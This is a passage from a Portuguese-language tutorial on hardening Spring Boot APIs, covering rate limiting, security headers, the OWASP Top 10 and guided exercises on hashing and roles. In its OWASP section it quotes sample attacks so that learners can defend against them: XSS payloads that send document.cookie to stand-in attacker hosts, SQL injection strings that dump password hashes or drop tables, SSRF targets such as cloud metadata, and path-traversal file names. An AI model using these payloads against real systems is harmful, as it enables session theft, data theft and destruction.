- **Versionamento e depreciação**: desligue versões antigas e vulneráveis da API.
- **Paginação obrigatória** nas listagens (evita despejo total de dados e negação de serviço).
- **Idempotência** (`Idempotency-Key`) em operações sensíveis como pagamentos.
- **Dependências atualizadas**: rode `mvn versions:display-dependency-updates`, **Dependabot** ou **Renovate**, e *scanners* como **OWASP Dependency-Check**.
- **Actuator protegido** (Fase 4): exponha só `health`/`info` publicamente.
- **Documentação da API (Swagger)** fora de produção, ou protegida.
- **Imagens Docker enxutas, executando como usuário não-root.**

### Mais exemplos na prática

#### Rate limit com Bucket4j e Redis

```xml
<dependency>
    <groupId>com.bucket4j</groupId>
    <artifactId>bucket4j-core</artifactId>
    <version><!-- confira a versão atual --></version>
</dependency>
```

```java
@Component
class RateLimitFilter extends OncePerRequestFilter {

    private final StringRedisTemplate redis;
    private static final int LIMITE = 5;
    private static final Duration JANELA = Duration.ofMinutes(1);

    @Override
    protected void doFilterInternal(HttpServletRequest req, HttpServletResponse res, FilterChain chain)
            throws ServletException, IOException {

        String chave = "rl:" + req.getRequestURI() + ":" + ipDe(req) +
                       ":" + Instant.now().getEpochSecond() / JANELA.toSeconds();

        Long atual = redis.opsForValue().increment(chave);
        if (atual != null && atual == 1L) redis.expire(chave, JANELA);

        if (atual != null && atual > LIMITE) {
            res.setStatus(429);
            res.setHeader("Retry-After", String.valueOf(JANELA.toSeconds()));
            res.setHeader("X-RateLimit-Limit", String.valueOf(LIMITE));
            res.setHeader("X-RateLimit-Remaining", "0");
            res.setContentType(MediaType.APPLICATION_PROBLEM_JSON_VALUE);
            res.getWriter().write("""
                {"title":"Muitas tentativas","status":429,"detail":"Aguarde e tente novamente"}""");
            return;
        }
        chain.doFilter(req, res);
    }

    @Override
    protected boolean shouldNotFilter(HttpServletRequest req) {
        return !req.getRequestURI().startsWith("/api/auth/");   // aplica só nas rotas sensíveis
    }

    private String ipDe(HttpServletRequest req) {
        // só confie em X-Forwarded-For se VOCÊ controla o proxy que o escreve
        String xff = req.getHeader("X-Forwarded-For");
        return (xff != null && CONFIO_NO_PROXY) ? xff.split(",")[0].trim() : req.getRemoteAddr();
    }
}
```

#### Atraso progressivo por conta (melhor que bloquear)

```java
@Service
class ControleDeTentativas {

    Duration atrasoPara(int falhas) {
        return switch (Math.min(falhas, 8)) {
            case 0, 1, 2 -> Duration.ZERO;
            case 3 -> Duration.ofSeconds(1);
            case 4 -> Duration.ofSeconds(3);
            case 5 -> Duration.ofSeconds(10);
            case 6 -> Duration.ofSeconds(30);
            default -> Duration.ofMinutes(5);
        };
    }
}
```

Bloqueio permanente por conta vira arma: o atacante erra a senha de propósito e tranca o usuário legítimo para fora.

#### Cabeçalhos de segurança, conferidos

```java
http.headers(h -> h
    .contentSecurityPolicy(csp -> csp.policyDirectives(
        "default-src 'none'; frame-ancestors 'none'; base-uri 'none'; form-action 'none'"))
    .httpStrictTransportSecurity(hsts -> hsts
        .includeSubDomains(true).maxAgeInSeconds(31536000))
    .referrerPolicy(r -> r.policy(ReferrerPolicyHeaderWriter.ReferrerPolicy.NO_REFERRER))
    .frameOptions(FrameOptionsConfig::deny)
    .permissionsPolicyHeader(p -> p.policy("geolocation=(), camera=(), microphone=()"))
    .cacheControl(Customizer.withDefaults()));
```

```bash
curl -sI https://api.loja.com/api/produtos | grep -iE 'strict|content-security|x-|referrer|permissions'
```

```text
strict-transport-security: max-age=31536000 ; includeSubDomains
content-security-policy: default-src 'none'; frame-ancestors 'none'
x-content-type-options: nosniff
x-frame-options: DENY
referrer-policy: no-referrer
permissions-policy: geolocation=(), camera=(), microphone=()
```

#### Limites de tamanho e de carga

```yaml
server:
  tomcat:
    max-http-form-post-size: 1MB
    max-swallow-size: 2MB
    connection-timeout: 5s
    threads.max: 200
spring:
  servlet.multipart:
    max-file-size: 5MB
    max-request-size: 10MB
  data.web.pageable:
    max-page-size: 100
```

```java
@GetMapping("/api/produtos")
Page<ProdutoResumo> listar(@PageableDefault(size = 20) Pageable p) { /* teto garantido acima */ }
```

#### Idempotência em operações sensíveis

```java
@PostMapping("/api/pagamentos")
ResponseEntity<PagamentoDto> pagar(@RequestHeader("Idempotency-Key") @NotBlank String chave,
                                   @Valid @RequestBody PagamentoRequest req) {
    return idempotencia.executar(chave, () -> service.pagar(req));
}
```

```java
@Service
class IdempotenciaService {

    private final StringRedisTemplate redis;

    <T> ResponseEntity<T> executar(String chave, Supplier<T> acao) {
        String k = "idem:" + chave;
        Boolean primeiro = redis.opsForValue().setIfAbsent(k, "EM_ANDAMENTO", Duration.ofHours(24));
        if (!Boolean.TRUE.equals(primeiro)) {
            String guardado = redis.opsForValue().get(k);
            if ("EM_ANDAMENTO".equals(guardado)) return ResponseEntity.status(409).build();
            return ResponseEntity.ok(desserializar(guardado));          // devolve o MESMO resultado
        }
        T resultado = acao.get();
        redis.opsForValue().set(k, serializar(resultado), Duration.ofHours(24));
        return ResponseEntity.ok(resultado);
    }
}
```

#### Log de auditoria sem vazar dados

```java
@Service
class AuditoriaService {

    private static final Logger log = LoggerFactory.getLogger("AUDITORIA");

    void registrar(String acao, Long usuarioId, Map<String, Object> dados) {
        log.info("acao={} usuario={} correlation={} dados={}",
            acao, usuarioId, MDC.get("correlationId"), sanitizar(dados));
    }

    private Map<String, Object> sanitizar(Map<String, Object> dados) {
        Set<String> proibidos = Set.of("senha", "token", "cartao", "cvv", "authorization");
        return dados.entrySet().stream().collect(Collectors.toMap(Map.Entry::getKey,
            e -> proibidos.contains(e.getKey().toLowerCase()) ? "***"
                 : String.valueOf(e.getValue()).replaceAll("[\\r\\n]", "_")));   // evita log forging
    }
}
```

| Registre | Nunca registre |
| --- | --- |
| Login (sucesso e falha), logout | Senha, token, cookie, `Authorization` |
| Troca de senha, mudança de papel | Cartão, CVV, documento completo |
| Acesso negado (403) e 429 | Corpo inteiro de requisições sensíveis |
| Ações administrativas com autor, alvo e horário | Dados pessoais sem necessidade (LGPD) |

#### Segredos e varredura no CI

```yaml
# .github/workflows/seguranca.yml
name: seguranca
on: [push, pull_request]
jobs:
  checagens:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with: { fetch-depth: 0 }
      - name: Varredura de segredos
        uses: gitleaks/gitleaks-action@v2
      - uses: actions/setup-java@v4
        with: { distribution: temurin, java-version: '25' }
      - name: Dependências vulneráveis
        run: ./mvnw -B org.owasp:dependency-check-maven:check
      - name: Testes
        run: ./mvnw -B verify
```

```bash
# rodando localmente antes de commitar
gitleaks detect --source . --verbose
./mvnw org.owasp:dependency-check-maven:check
```

#### Checklist de produção

```text
[ ] HTTPS obrigatório, HSTS ligado, redirecionamento de HTTP
[ ] Cabeçalhos de segurança conferidos com curl -I
[ ] Rate limit em login, cadastro e recuperação de senha
[ ] Paginação com teto e limites de upload
[ ] Erros sem stack trace, com id de correlação no log
[ ] Segredos em cofre/variáveis; secret scanning no CI
[ ] Actuator e Swagger protegidos ou desligados
[ ] Dependências atualizadas (Dependabot/Renovate)
[ ] Usuário do banco sem privilégios administrativos
[ ] Container sem root, imagem enxuta e atualizada
[ ] Logs de auditoria com quem, o quê, quando — e sem dado sensível
```

---

### Erros comuns

- Um único endpoint de login **sem** limite de tentativas.
- Stack trace ou mensagem do banco devolvidos ao cliente.
- Listagens sem teto de `size`.
- Segredos no Git (e "apaguei no commit seguinte": o histórico mantém).
- Logar o corpo completo de `/login`.
- Swagger e Actuator abertos em produção.

### Exercícios

1. Rode `curl -I` na sua API e liste os cabeçalhos de segurança presentes; ajuste a CSP.
2. Implemente limite de 5 tentativas/minuto no login, devolvendo 429 com `Retry-After`.
3. Force um erro de banco e confirme que **nada interno** chega ao cliente (só no log, com `traceId`).
4. Instale o `gitleaks` (ou ative o *secret scanning* do GitHub) e prove que ele pega um segredo plantado.

---

## 11. Proteção contra vulnerabilidades comuns (OWASP)

A **OWASP** (*Open Worldwide Application Security Project*) mantém referências gratuitas. As duas mais conhecidas são o **OWASP Top 10** (riscos de aplicações web) e o **OWASP API Security Top 10** (riscos específicos de APIs). Use-as como **checklist de revisão**.

> As listas são revisadas periodicamente e os números/nomes mudam entre edições. Os exemplos abaixo seguem a lógica das edições recentes; **confira a edição vigente** em [owasp.org](https://owasp.org/www-project-top-ten/) e em [owasp.org/API-Security](https://owasp.org/API-Security/).

### OWASP Top 10 (web): visão geral

| Risco | Em uma frase | Defesa principal |
| --- | --- | --- |
| **Broken Access Control** | Usuário acessa o que não devia | Negar por padrão; checar posse e papel **no servidor** |
| **Cryptographic Failures** | Dados sensíveis expostos | TLS, hash de senha forte, nada de criptografia caseira |
| **Injection** | Entrada vira comando (SQL, SO, LDAP) | Consultas **parametrizadas**, validação |
| **Insecure Design** | Falha de projeto, não de código | Modelagem de ameaças, requisitos de segurança |
| **Security Misconfiguration** | Padrões inseguros, serviços expostos | Hardening, ambientes separados, revisar defaults |
| **Vulnerable Components** | Biblioteca com falha conhecida | Atualizar, escanear dependências |
| **Identification & Authentication Failures** | Login fraco, sessão mal gerida | MFA, limites, políticas de senha, tokens curtos |
| **Software & Data Integrity Failures** | Atualizações/dados sem verificação | Assinar/verificar artefatos, CI seguro |
| **Logging & Monitoring Failures** | Ataque passa despercebido | Logs úteis, alertas |
| **SSRF** | Servidor induzido a requisitar destinos internos | *Allowlist* de URLs, bloquear IPs internos |

### 1. Injeção de SQL (e como o JPA ajuda)

```java
// VULNERÁVEL: concatenação
String sql = "SELECT * FROM usuario WHERE email = '" + email + "'";
// email = ' OR '1'='1   → devolve todos os usuários
// email = '; DROP TABLE usuario; --

// SEGURO: parâmetros
jdbc.queryForObject("SELECT * FROM usuario WHERE email = ?", mapper, email);

// SEGURO: Spring Data / JPQL com parâmetro nomeado
@Query("select u from Usuario u where lower(u.email) = lower(:email)")
Optional<Usuario> buscar(@Param("email") String email);
```

O `PreparedStatement` envia **o comando e os dados separados**; o banco **nunca** interpreta o dado como SQL. Os métodos derivados do Spring Data e o JPQL com parâmetros já são seguros. O risco volta quando você **concatena** strings em `@Query`, `nativeQuery`, `JdbcTemplate`, `EntityManager.createQuery(...)` ou em `ORDER BY` dinâmico (parâmetros não valem para nomes de coluna: use *allowlist*).

```java
// ORDER BY dinâmico seguro: allowlist de colunas
private static final Set<String> COLUNAS = Set.of("nome", "preco", "criadoEm");
Sort ordenar(String campo) {
    if (!COLUNAS.contains(campo)) throw new IllegalArgumentException("campo inválido");
    return Sort.by(campo);
}
```

### 2. XSS (Cross-Site Scripting)

Quando dado do usuário é **renderizado como HTML/JS** no navegador de outra pessoa:

```html
<!-- comentário do atacante gravado no banco -->
<script>fetch('https://atacante.com/?c=' + document.cookie)</script>
```

Defesas: **escapar na saída** (Thymeleaf escapa por padrão; no React, o JSX também), **CSP** restritiva, cookies `HttpOnly`, **nunca** `innerHTML`/`dangerouslySetInnerHTML` com dado não confiável e sanitização de HTML (OWASP Java HTML Sanitizer) se precisar aceitar HTML. Uma API JSON devolve `Content-Type: application/json` (não executa script), mas o **front** que a consome é quem deve escapar.

### 3. Broken Object Level Authorization (BOLA / IDOR)

O risco **nº 1** do **OWASP API Security**: trocar o ID na URL e acessar o dado de outro (tópico 8). Defesas: filtrar por dono na consulta, checar posse em **toda** operação sobre um objeto, e usar identificadores **não sequenciais** (UUID) como camada extra, **nunca como a defesa principal**.

### 4. Broken Function Level Authorization

Funções administrativas acessíveis a quem não é admin, por exemplo `DELETE /api/usuarios/{id}` sem regra de papel. Defesa: regras de papel **no servidor** em toda rota e método, e `anyRequest().denyAll()` como último passo.

### 5. Mass Assignment e exposição excessiva de dados

Aceitar campos demais na entrada (`"papel":"ADMIN"`) e devolver campos demais na saída (`senhaHash`). Defesa: **DTOs de entrada e saída**, nunca entidades.

### 6. Falhas de autenticação

Senhas fracas, sem limite de tentativas, tokens sem expiração, recuperação de senha insegura, enumeração de usuários. Defesas: BCrypt/Argon2, rate limit, MFA, tokens curtos, mensagens uniformes, links de recuperação de uso único.

### 7. Misconfiguração

| Problema | Correção |
| --- | --- |
| Console H2, Swagger, Actuator abertos | Desligar ou proteger; perfis por ambiente |
| `ddl-auto=update/create` em produção | Migrations (Flyway); `validate` |
| Credenciais padrão (`admin/admin`) | Remover, forçar troca |
| Stack trace visível | `server.error.include-*=never` |
| Debug ligado em produção | Perfil `prod` sem `DEBUG` |
| Portas de banco/cache expostas à internet | Rede privada, firewall |

### 8. Componentes vulneráveis

Caso célebre: **Log4Shell (2021)**, uma falha crítica no Log4j2 explorada em larga escala. Lição: dependências **são** superfície de ataque. Mantenha-as atualizadas e escaneie:

```bash
mvn org.owasp:dependency-check-maven:check        # OWASP Dependency-Check
mvn versions:display-dependency-updates
```

Ative **Dependabot** no GitHub, que abre PRs de atualização e alerta sobre vulnerabilidades conhecidas.

### 9. SSRF (*Server-Side Request Forgery*)

Se sua API **busca uma URL informada pelo usuário** (importar imagem, *webhook*, *preview* de link), o atacante pode apontar para `http://169.254.169.254/` (metadados da nuvem) ou serviços internos.

```java
// Esboço de defesa: allowlist de hosts + bloqueio de IPs internos
void validar(URI uri) {
    if (!Set.of("https").contains(uri.getScheme())) throw new IllegalArgumentException();
    if (!HOSTS_PERMITIDOS.contains(uri.getHost()))   throw new IllegalArgumentException();
    InetAddress ip = InetAddress.getByName(uri.getHost());
    if (ip.isAnyLocalAddress() || ip.isLoopbackAddress() || ip.isSiteLocalAddress() || ip.isLinkLocalAddress())
        throw new IllegalArgumentException("destino interno");
}
```

Além disso, desabilite redirecionamentos automáticos, ou revalide a cada salto, e aplique **timeouts** (Fase 4).

### 10. Consumo irrestrito de recursos

Sem limites: paginação sem teto, upload gigante, JSON profundamente aninhado, consultas pesadas, ausência de rate limit. Defesa: limites de tamanho, `size` máximo, timeouts, rate limit e cache.

### 11. Desserialização insegura

Evite desserializar **dados não confiáveis** em objetos arbitrários (`ObjectInputStream`, *polymorphic typing* aberto do Jackson, `enableDefaultTyping`). Prefira JSON para **DTOs fixos** (`record`), e desabilite tipagem polimórfica aberta.

### 12. Upload de arquivos

Valide **tipo real** (não só a extensão), limite o tamanho, **renomeie** o arquivo (gere um nome seu), guarde **fora** do diretório servido, nunca execute o conteúdo e escaneie vírus se aplicável. Cuidado com *path traversal* (`../../etc/passwd`):

```java
Path destino = pastaBase.resolve(nomeGerado).normalize();
if (!destino.startsWith(pastaBase)) throw new SecurityException("caminho inválido");
```

### Modelagem de ameaças (STRIDE)

Pense como atacante **antes** de codar. Para cada fluxo, pergunte pelas seis ameaças:

| Letra | Ameaça | Pergunta |
| --- | --- | --- |
| **S** | *Spoofing* (falsificar identidade) | Como alguém finge ser outro? |
| **T** | *Tampering* (adulterar dados) | O que pode ser alterado no caminho? |
| **R** | *Repudiation* (negar ação) | Temos prova de quem fez o quê? |
| **I** | *Information disclosure* | Que dado pode vazar? |
| **D** | *Denial of service* | O que derruba o serviço? |
| **E** | *Elevation of privilege* | Como alguém ganha mais poder? |

### Ferramentas para praticar

| Ferramenta | Uso |
| --- | --- |
| **OWASP Juice Shop** | Aplicação **propositalmente vulnerável** para treinar ataques (em ambiente local) |
| **OWASP WebGoat** | Lições guiadas, em Java/Spring |
| **OWASP ZAP** | *Scanner* de vulnerabilidades web |
| **SonarQube / SpotBugs + Find Security Bugs** | Análise estática de código |
| **OWASP Dependency-Check, Dependabot, Snyk** | Dependências vulneráveis |
| **gitleaks / trufflehog** | Segredos no repositório |

Pratique **apenas** em ambientes seus ou criados para isso. Atacar sistemas de terceiros sem autorização é crime.

### Mais exemplos na prática

#### Injeção de SQL, do ataque à correção

```java
// VULNERÁVEL
@Query(value = "select * from usuario where email = '" + "#{#email}" + "'", nativeQuery = true)
List<Usuario> buscar(String email);

String sql = "select * from produto where nome like '%" + termo + "%'";
jdbcTemplate.queryForList(sql);
```

```text
termo = ' union select senha_hash, email, null, null from usuario --
termo = '; drop table pedido; --
email = ' or '1'='1
```

```java
// SEGURO: parâmetros (o banco nunca interpreta o valor como comando)
jdbc.sql("select id, nome from produto where nome like :termo")
    .param("termo", "%" + termo + "%")
    .query(Produto.class).list();

@Query("select u from Usuario u where lower(u.email) = lower(:email)")
Optional<Usuario> buscar(@Param("email") String email);
```

```java
// o que parâmetros NÃO resolvem: nome de coluna e direção de ordenação
private static final Set<String> ORDENAVEIS = Set.of("nome", "preco", "criadoEm");

Sort ordenacaoSegura(String campo, String direcao) {
    if (!ORDENAVEIS.contains(campo)) throw new IllegalArgumentException("campo inválido");
    Sort.Direction d = "desc".equalsIgnoreCase(direcao) ? Sort.Direction.DESC : Sort.Direction.ASC;
    return Sort.by(d, campo);
}
```

#### XSS: o que o back-end pode fazer

```java
// API JSON: devolva JSON de verdade, não HTML
@GetMapping(value = "/api/comentarios", produces = MediaType.APPLICATION_JSON_VALUE)
List<ComentarioDto> listar() { /* … */ }
```

```java
// se precisa ACEITAR HTML (editor de texto rico), sanitize na entrada
// dependência: org.owasp.html:owasp-java-html-sanitizer
private static final PolicyFactory POLITICA = Sanitizers.FORMATTING
    .and(Sanitizers.LINKS).and(Sanitizers.BLOCKS);

String limpar(String htmlDoUsuario) { return POLITICA.sanitize(htmlDoUsuario); }
```

```text
Entrada: <p onclick="roubar()">Oi <script>fetch('//mal.com?c='+document.cookie)</script></p>
Saída:   <p>Oi </p>
```

```java
// CSP restritiva na API (tópico 10) e cookies HttpOnly completam a defesa
http.headers(h -> h.contentSecurityPolicy(c -> c.policyDirectives("default-src 'none'")));
```

#### SSRF: validando URLs informadas pelo usuário

```java
@Service
class BuscadorDeImagem {

    private static final Set<String> HOSTS = Set.of("cdn.loja.com", "images.parceiro.com");

    byte[] baixar(String urlInformada) {
        URI uri = URI.create(urlInformada);
        validar(uri);
        return RestClient.create().get().uri(uri)
            .retrieve().body(byte[].class);
    }

    private void validar(URI uri) {
        if (!"https".equals(uri.getScheme())) throw new EntradaInvalida("apenas https");
        if (!HOSTS.contains(uri.getHost()))   throw new EntradaInvalida("host não permitido");
        try {
            for (InetAddress ip : InetAddress.getAllByName(uri.getHost())) {
                if (ip.isLoopbackAddress() || ip.isAnyLocalAddress()
                    || ip.isSiteLocalAddress() || ip.isLinkLocalAddress()) {
                    throw new EntradaInvalida("destino interno");     // bloqueia 127.x, 10.x, 169.254.x
                }
            }
        } catch (UnknownHostException e) { throw new EntradaInvalida("host inválido"); }
    }
}
```

```text
Alvos clássicos de SSRF:
http://169.254.169.254/latest/meta-data/        credenciais da nuvem
http://localhost:8080/actuator/env              configuração interna
http://10.0.0.5:5432/                           banco na rede privada
file:///etc/passwd                              arquivo local
```

Também desative redirecionamentos automáticos (ou revalide a cada salto) e aplique timeout.

#### Upload de arquivos

```java
@PostMapping(value = "/api/arquivos", consumes = MediaType.MULTIPART_FORM_DATA_VALUE)
ArquivoDto enviar(@RequestPart MultipartFile arquivo) throws IOException {

    if (arquivo.isEmpty() || arquivo.getSize() > 5 * 1024 * 1024) throw new EntradaInvalida("tamanho");

    // 1) valide o conteúdo REAL, não a extensão nem o content-type enviado
    String tipo = new Tika().detect(arquivo.getInputStream());
    if (!Set.of("image/png", "image/jpeg", "application/pdf").contains(tipo)) {
        throw new EntradaInvalida("tipo não permitido: " + tipo);
    }

    // 2) gere o nome você mesmo; nunca use o nome enviado
    String nome = UUID.randomUUID() + extensaoDe(tipo);

    // 3) grave fora do diretório servido, conferindo o caminho final
    Path destino = pastaBase.resolve(nome).normalize();
    if (!destino.startsWith(pastaBase)) throw new SecurityException("caminho inválido");

    arquivo.transferTo(destino);
    return new ArquivoDto(nome, tipo, arquivo.getSize());
}
```

```text
Nomes de arquivo maliciosos:
../../../../etc/cron.d/backdoor
..\..\windows\system32\drivers\etc\hosts
shell.jsp%00.png
```

#### Desserialização e tipagem polimórfica

```java
// PERIGOSO: permite ao atacante escolher a classe a ser instanciada
mapper.activateDefaultTyping(LaissezFaireSubTypeValidator.instance, DefaultTyping.NON_FINAL);

// SEGURO: tipos fechados e declarados
@JsonTypeInfo(use = JsonTypeInfo.Id.NAME, property = "tipo")
@JsonSubTypes({
    @JsonSubTypes.Type(value = PagamentoPix.class,    name = "PIX"),
    @JsonSubTypes.Type(value = PagamentoCartao.class, name = "CARTAO")
})
sealed interface PagamentoRequest permits PagamentoPix, PagamentoCartao {}
```

Nunca use `ObjectInputStream` com dados vindos de fora.

#### Verificando dependências e imagem

```bash
./mvnw org.owasp:dependency-check-maven:check          # relatório em target/dependency-check-report.html
./mvnw versions:display-dependency-updates
trivy image loja:1.0                                   # vulnerabilidades da imagem Docker
docker scout cves loja:1.0
```

```yaml
# .github/dependabot.yml
version: 2
updates:
  - package-ecosystem: maven
    directory: "/"
    schedule: { interval: weekly }
    open-pull-requests-limit: 5
  - package-ecosystem: docker
    directory: "/"
    schedule: { interval: weekly }
```

#### Praticando com aplicações vulneráveis

```bash
docker run --rm -p 3000:3000 bkimminich/juice-shop          # OWASP Juice Shop
docker run --rm -p 8080:8080 webgoat/webgoat                # OWASP WebGoat (Java/Spring)
docker run --rm -t ghcr.io/zaproxy/zaproxy zap-baseline.py -t http://host.docker.internal:8080
```

Use **somente** em ambientes seus. Testar sistemas de terceiros sem autorização é crime.

#### STRIDE aplicado ao login desta fase

| Ameaça | No fluxo de login | Defesa adotada |
| --- | --- | --- |
| **S**poofing | Fingir ser outro usuário | Senha com BCrypt, MFA, token assinado |
| **T**ampering | Alterar o papel dentro do JWT | Assinatura verificada; algoritmo fixo |
| **R**epudiation | "Não fui eu que cancelei" | Log de auditoria com autor, ação e horário |
| **I**nformation disclosure | Descobrir quem tem conta | Mensagens uniformes; erros sem detalhe |
| **D**enial of service | Força bruta e flood no login | Rate limit, atraso progressivo, timeouts |
| **E**levation of privilege | Virar admin pelo cadastro | DTO fechado; papel definido no servidor |

#### Revisão final, em forma de perguntas

```text
1. Toda rota que altera estado exige autenticação E autorização?
2. Todo acesso a um objeto por id verifica o DONO, não só o papel?
3. Alguma consulta concatena string vinda do usuário?
4. Algum erro devolve stack trace, SQL ou nome de classe?
5. Existe limite de tentativas no login e nas rotas caras?
6. Todos os segredos estão fora do repositório?
7. As dependências foram atualizadas no último mês?
8. Existe teste automatizado que PROVA cada negativa (401, 403, 404)?
```

---

### Erros comuns

- Tratar segurança como "fase final" em vez de requisito desde o desenho.
- Corrigir o sintoma (esconder um botão) e não a causa (falta de autorização no servidor).
- Confiar em ofuscação (`/api/segredo-123`) como proteção.
- Nunca atualizar dependências.
- Implementar criptografia ou autenticação **caseira**.

### Exercícios

1. Suba o **Juice Shop** (`docker run -p 3000:3000 bkimminich/juice-shop`) e explore ao menos uma falha de injeção e uma de controle de acesso.
2. Escreva uma consulta vulnerável a SQL injection (em ambiente de estudo), explore-a e corrija com parâmetros.
3. Rode o **OWASP Dependency-Check** no seu projeto e analise o relatório.
4. Faça um STRIDE de uma página: login → emissão de JWT → chamada à API.

---

## Prática guiada: da senha protegida à API endurecida

Doze exercícios **resolvidos**, construindo uma API de autenticação peça por peça. Cada nível assume o anterior, e ao fim do nível 4 você tem o projeto integrador quase inteiro.

| Nível | O que você pratica | Exercícios | Tempo |
| --- | --- | --- | --- |
| 1 — Primeiros passos | Ligar o Security, hash de senha, papéis | 1.1 a 1.3 | ~2 h |
| 2 — Fundamentos aplicados | Usuários no banco, JWT, rotas por papel | 2.1 a 2.3 | ~5 h |
| 3 — Intermediário | Refresh com rotação, posse do dado, CORS | 3.1 a 3.3 | ~5 h |
| 4 — Avançado | Rate limit, recuperação de senha | 4.1 a 4.2 | ~4 h |
| 5 — Desafio | Endurecimento e testes, sem solução pronta | 5.1 | ~4 h |

> Tudo aqui roda **na sua máquina**. Nunca aponte estes exercícios para sistemas de terceiros.

---

### Nível 1 — Primeiros passos

#### 1.1 O que muda ao adicionar o starter

**Objetivo:** ver o padrão seguro do Boot antes de configurar qualquer coisa.
**Usa:** tópico 1.

```xml
<dependency>
    <groupId>org.springframework.boot</groupId>
    <artifactId>spring-boot-starter-security</artifactId>
</dependency>
```

```java
@RestController
class RotasController {
    @GetMapping("/api/publico/ping")   String publico()  { return "pong"; }
    @GetMapping("/api/privado/dados")  String privado()  { return "segredo"; }
}
```

Suba sem configurar nada e leia o log:

```text
Using generated security password: 8f3a2c10-5b7e-4a9d-bc21-7e0f4d6a1b33
This generated password is for development use only.
```

```bash
curl -i localhost:8080/api/publico/ping            # 401
curl -s -u user:8f3a2c10-... localhost:8080/api/publico/ping   # pong
```

Agora assuma o controle:

```java
@Configuration
@EnableWebSecurity
class SecurityConfig {

    @Bean
    SecurityFilterChain api(HttpSecurity http) throws Exception {
        return http
            .csrf(AbstractHttpConfigurer::disable)                 // API Bearer; veja o 3.3
            .sessionManagement(s -> s.sessionCreationPolicy(SessionCreationPolicy.STATELESS))
            .authorizeHttpRequests(a -> a
                .requestMatchers("/api/publico/**").permitAll()
                .anyRequest().authenticated())                     // negar por padrão
            .httpBasic(Customizer.withDefaults())
            .build();
    }
}
```

**Verifique:**

```bash
curl -i localhost:8080/api/publico/ping     # 200, sem credencial
curl -i localhost:8080/api/privado/dados    # 401
```

```yaml
logging.level.org.springframework.security: DEBUG
```

Liste, a partir do log, os filtros que a sua requisição atravessou e em que ordem. Esse é o exercício.

---

#### 1.2 Senhas: o certo e o errado, lado a lado

**Objetivo:** sentir na prática por que hash rápido não serve.
**Usa:** tópico 3.

```java
package br.com.loja.pratica.seguranca;

import java.security.MessageDigest;
import java.util.HexFormat;
import org.springframework.boot.CommandLineRunner;
import org.springframework.security.crypto.bcrypt.BCryptPasswordEncoder;
import org.springframework.stereotype.Component;

@Component
class ComparacaoDeHash implements CommandLineRunner {

    @Override public void run(String... args) throws Exception {
        String senha = "MinhaSenhaForte#2026";

        var sha = MessageDigest.getInstance("SHA-256");
        System.out.println("sha256 #1 = " + HexFormat.of().formatHex(sha.digest(senha.getBytes())));
        System.out.println("sha256 #2 = " + HexFormat.of().formatHex(sha.digest(senha.getBytes())));

        var bcrypt = new BCryptPasswordEncoder(12);
        String h1 = bcrypt.encode(senha), h2 = bcrypt.encode(senha);
        System.out.println("bcrypt #1 = " + h1);
        System.out.println("bcrypt #2 = " + h2);
        System.out.println("h1 == h2 ? " + h1.equals(h2));                 // false
        System.out.println("matches h1? " + bcrypt.matches(senha, h1));    // true
        System.out.println("matches h2? " + bcrypt.matches(senha, h2));    // true

        for (int custo = 8; custo <= 14; custo += 2) {
            long t0 = System.nanoTime();
            new BCryptPasswordEncoder(custo).encode(senha);
            System.out.printf("custo %2d -> %4d ms%n", custo, (System.nanoTime() - t0) / 1_000_000);
        }
    }
}
```

**Verifique:** os dois SHA-256 são idênticos (daí as *rainbow tables*); os dois BCrypt são diferentes e ambos passam em `matches`. Anote os tempos e **escolha o seu custo**: o maior que fique entre 100 e 500 ms na sua máquina.

**Vá além:** tente `bcrypt.encode()` com uma senha de 100 caracteres e descubra o limite de 72 bytes.

---

#### 1.3 Papéis e os códigos 401 e 403

**Objetivo:** distinguir "não sei quem é você" de "sei, mas você não pode".
**Usa:** tópicos 2 e 7.

```java
@Bean
PasswordEncoder passwordEncoder() { return new BCryptPasswordEncoder(12); }

@Bean
UserDetailsService usuariosDeTeste(PasswordEncoder encoder) {
    return new InMemoryUserDetailsManager(
        User.withUsername("ana").password(encoder.encode("senha-de-teste-1")).roles("USER").build(),
        User.withUsername("root").password(encoder.encode("senha-de-teste-2")).roles("ADMIN", "USER").build());
}
```

```java
http.authorizeHttpRequests(a -> a
    .requestMatchers("/api/publico/**").permitAll()
    .requestMatchers("/api/admin/**").hasRole("ADMIN")
    .requestMatchers("/api/**").hasAnyRole("USER", "ADMIN")
    .anyRequest().denyAll());
```

```java
@RestController
class AdminController {
    @GetMapping("/api/admin/usuarios") List<String> listar() { return List.of("ana", "root"); }
}
```

**Verifique os três casos:**

```bash
curl -i localhost:8080/api/admin/usuarios                          # 401 (sem credencial)
curl -i -u ana:senha-de-teste-1 localhost:8080/api/admin/usuarios  # 403 (autenticada, sem papel)
curl -i -u root:senha-de-teste-2 localhost:8080/api/admin/usuarios # 200
```

**Pegadinha proposital:** troque `hasRole("ADMIN")` por `hasRole("ROLE_ADMIN")` e veja o 403 aparecer até para o root. O Spring já acrescenta o prefixo.

---

### Nível 2 — Fundamentos aplicados

#### 2.1 Usuários de verdade, no banco

**Objetivo:** substituir os usuários em memória pelo banco da Fase 5.
**Usa:** tópicos 2 e 3.

```sql
-- V10__usuarios.sql
create table usuario (
  id            bigint generated always as identity primary key,
  email         varchar(180) not null,
  senha_hash    varchar(100) not null,
  nome          varchar(120) not null,
  ativo         boolean      not null default true,
  token_version integer      not null default 0,
  falhas_login  integer      not null default 0,
  bloqueado_ate timestamptz,
  criado_em     timestamptz  not null default now(),
  constraint uk_usuario_email unique (email)
);

create table papel (
  id bigint generated always as identity primary key,
  nome varchar(40) not null unique
);
insert into papel (nome) values ('ADMIN'), ('USER');

create table usuario_papel (
  usuario_id bigint not null references usuario(id) on delete cascade,
  papel_id   bigint not null references papel(id),
  primary key (usuario_id, papel_id)
);
```

```java
@Service
class UsuarioDetailsService implements UserDetailsService {

    private final UsuarioRepository repo;
    UsuarioDetailsService(UsuarioRepository repo) { this.repo = repo; }

    @Override
    @Transactional(readOnly = true)
    public UserDetails loadUserByUsername(String email) {
        Usuario u = repo.buscarComPapeis(email)
            .orElseThrow(() -> new UsernameNotFoundException("Credenciais inválidas"));
        return new UsuarioAutenticado(u, u.getPapeis().stream()
            .map(p -> new SimpleGrantedAuthority("ROLE_" + p.getNome()))
            .collect(Collectors.toList()));
    }
}
```

```java
@Query("select distinct u from Usuario u left join fetch u.papeis where lower(u.email) = lower(:email)")
Optional<Usuario> buscarComPapeis(@Param("email") String email);
```

```java
@Service
class CadastroService {

    @Transactional
    public void cadastrar(CadastroRequest req) {
        Papel user = papeis.findByNome("USER").orElseThrow();
